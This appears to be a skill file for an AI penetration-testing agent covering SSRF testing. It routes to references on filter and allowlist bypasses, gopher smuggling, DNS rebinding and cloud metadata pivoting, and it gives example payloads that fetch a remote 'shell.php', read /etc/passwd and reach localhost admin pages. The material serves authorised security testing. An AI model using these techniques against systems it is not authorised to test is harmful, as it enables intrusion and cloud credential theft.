---
name: web-injection-ssrf
description: "Test direct and blind SSRF, URL-parser and allowlist bypasses, non-HTTP schemes, internal pivots and cloud metadata access. OWASP WSTG Server-Side Request Forgery testing (WSTG-INPV-19) — direct and blind SSRF via URL/file/PDF-generator vectors, an extensive localhost/127.0.0.1 filter-bypass catalogue (decimal/octal/shortened/alt-loopback/IPv6/IPv4-mapped-IPv6 notation), domain-allowlist bypasses for broken URL parsers (userinfo confusion, URL fragments, open-redirect chaining, CIDR notation, per-octet encoded IPs, TLD confusion, JAR scheme unwrapping, PHP filter_var() gaps), DNS rebinding against validate-then-fetch filters, a non-HTTP URL scheme exploitation matrix (file/dict/sftp/tftp/ldap/gopher, including gopher-based raw-protocol smuggling), upgrading a response-echoing SSRF to stored/reflected XSS, and cloud-metadata-endpoint pivoting. Use whenever the server itself fetches a URL, file path, or resource on the attacker's behalf."
cwe: [CWE-918]
---

# Web Server-Side Request Forgery (SSRF)

**Routing**: this skill is the "server issues an attacker-directed request" primitive. XXE reaches the identical outcome through an XML-parsing entry point — see `web-injection-xml`. Other non-SQL/XSS injection classes stay in `web-injection-other`; HTTP-framing/header injection is `web-injection-http`; insecure deserialization is `web-injection-deserialization`. Your value lands inside a URL the server builds but does not choose its host → server-side parameter pollution, `skill_ref('web-injection-other', 'parser-injection')`.

## Server-Side Request Forgery — SSRF (WSTG-INPV-19)

Make the *server* issue a request on the attacker's behalf, reaching internal-only resources or reading local files.

```http
GET https://example.com/page?page=about.php
```
```
Load external content:  ?page=https://malicioussite.com/shell.php
Access restricted page: ?page=http://localhost/admin  or  ?page=http://127.0.0.1/admin
Read a local file:      ?page=file:///etc/passwd
```
Applies to any HTTP method and any input location — headers and cookies
included, not just query params.

## Using the references

Confirm the primitive first, then read only the file for the filter class you actually hit.

| When | Reference |
|---|---|
| Confirming the primitive — entry-point families (imports, webhooks, PDF renderers), **blind** exploitation + out-of-band oracle workflow (Burp Collaborator/`interactsh`), **response-diff fetch-vs-echo** method, error/timing oracles for blind extraction, **PDF-generator** vector (`<iframe src="file://">`, CSS `url()`) | `references/detection-vectors.md` |
| A filter blocks you — `localhost`/`127.0.0.1` catalogue (decimal/octal/shortened/alt-loopback/IPv6/IPv4-mapped-IPv6), domain-allowlist bypasses for broken URL parsers (userinfo confusion, URL fragment, open-redirect chaining, CIDR, per-octet encoded IPs, TLD confusion, JAR scheme, PHP `filter_var()` gaps), an **allowlisted host that serves files users upload**, **DNS rebinding** against validate-then-fetch | `references/filter-bypass.md` |
| The sink follows redirects or resolves twice — per-hop revalidation tests, **redirect-loop technique** to surface blind responses (bounded), status-code semantics, rebinding tooling/TOCTOU, extra loopback spellings (`0`, `[::]`, `localhost.`, IPv6 metadata) | `references/redirect-revalidation.md` |
| Turning it into impact — non-HTTP **URL scheme** matrix (file/dict/sftp/tftp/ldap/**gopher** raw-protocol smuggling with payload construction), a **writable Redis**: which session, cache or queue key the server deserializes, **upgrade to stored/reflected XSS**, internal-target pivoting | `references/schemes-escalation.md` |
| Cloud metadata endpoints — inline AWS IMDSv1/v2, Azure (`Metadata: true`), GCP (`Metadata-Flavor: Google`) request shapes to confirm impact without loading the provider skills, then routing to them. **If a cloud credential/token body is returned by the sink, this skill's job ends** — next step is `skill_ref('cloud-aws-methodology', 'compute-ec2-access')` / `skill_ref('cloud-azure-methodology', 'compute-vms')` / `skill_ref('cloud-gcp-methodology', 'compute-engine')` (the stop-and-route rule is stated in the reference) | `references/metadata-endpoints.md` |

## Method

1. **Find the fetch** — any parameter naming a URL, hostname, file path, or
   resource; any "import from URL"/webhook/callback/preview feature. Headers
   and cookies count.
2. **Confirm it fires** — a response you can see, or an out-of-band hit. No
   visible output is not a negative; build the oracle
   (`detection-vectors.md`).
3. **Beat the filter** — identify *what* is inspected (literal blocklist,
   allowlist + URL parser, or pre-fetch resolved IP), then pick the matching
   bypass class (`filter-bypass.md`).
4. **Escalate** — reach internal services, widen with non-HTTP schemes, and
   check response-echo for an XSS second finding (`schemes-escalation.md`).
5. **On a cloud host** — confirm the metadata endpoint inline
   (`metadata-endpoints.md`); if the sink returns a cloud credential/token body,
   this skill's job ends — `skill_ref('cloud-aws-methodology', 'compute-ec2-access')` /
   `skill_ref('cloud-azure-methodology', 'compute-vms')` /
   `skill_ref('cloud-gcp-methodology', 'compute-engine')` takes over, never act on it here.

## Tools

Burp Suite (Collaborator for blind confirmation), `interactsh`, SSRFmap,
Gopherus (gopher:// payload generation for Redis/Memcached/SMTP/MySQL),
recollapse (URL-parser mutation fuzzing).

**Operator-provisioned:** `interactsh-client` and `recollapse`. Check
`command -v interactsh-client` and `command -v recollapse` before their workflows;
if missing, hand back the exact prerequisite (the named executable on the pod's PATH).
Workers never install or reimplement them (`rules/core.md` §5); use only approved
callback destinations.

SSRFmap and Gopherus are present in Exegol FULL, but their interactive aliases are not
exec/job commands. Run SSRFmap from `/opt/tools/SSRFmap` with
`/opt/tools/SSRFmap/venv/bin/python3 /opt/tools/SSRFmap/ssrfmap.py`;
Gopherus uses `/opt/tools/Gopherus/venv/bin/python2 /opt/tools/Gopherus/gopherus.py`.
Check the paths and each tool's help first; surface missing paths rather than installing.

## Next steps

SSRF into cloud metadata: confirm with `references/metadata-endpoints.md`, then hand off to the provider skill (`skill_ref('cloud-aws-methodology', 'compute-ec2-access')` / `skill_ref('cloud-azure-methodology', 'compute-vms')` / `skill_ref('cloud-gcp-methodology', 'compute-engine')`). WSTG overall framework and report structure: `web-methodology`.

- The input is a structured format (binary, positional, length-prefixed, signed) whose validated fields take no URL, and the server fetches something from the stored record later → test the regions the validator does not own for a URL or host it will dereference (trailing data with the size field adjusted, optional sections, free-form fields): `web-injection-other`, section "Structured inputs that validate".
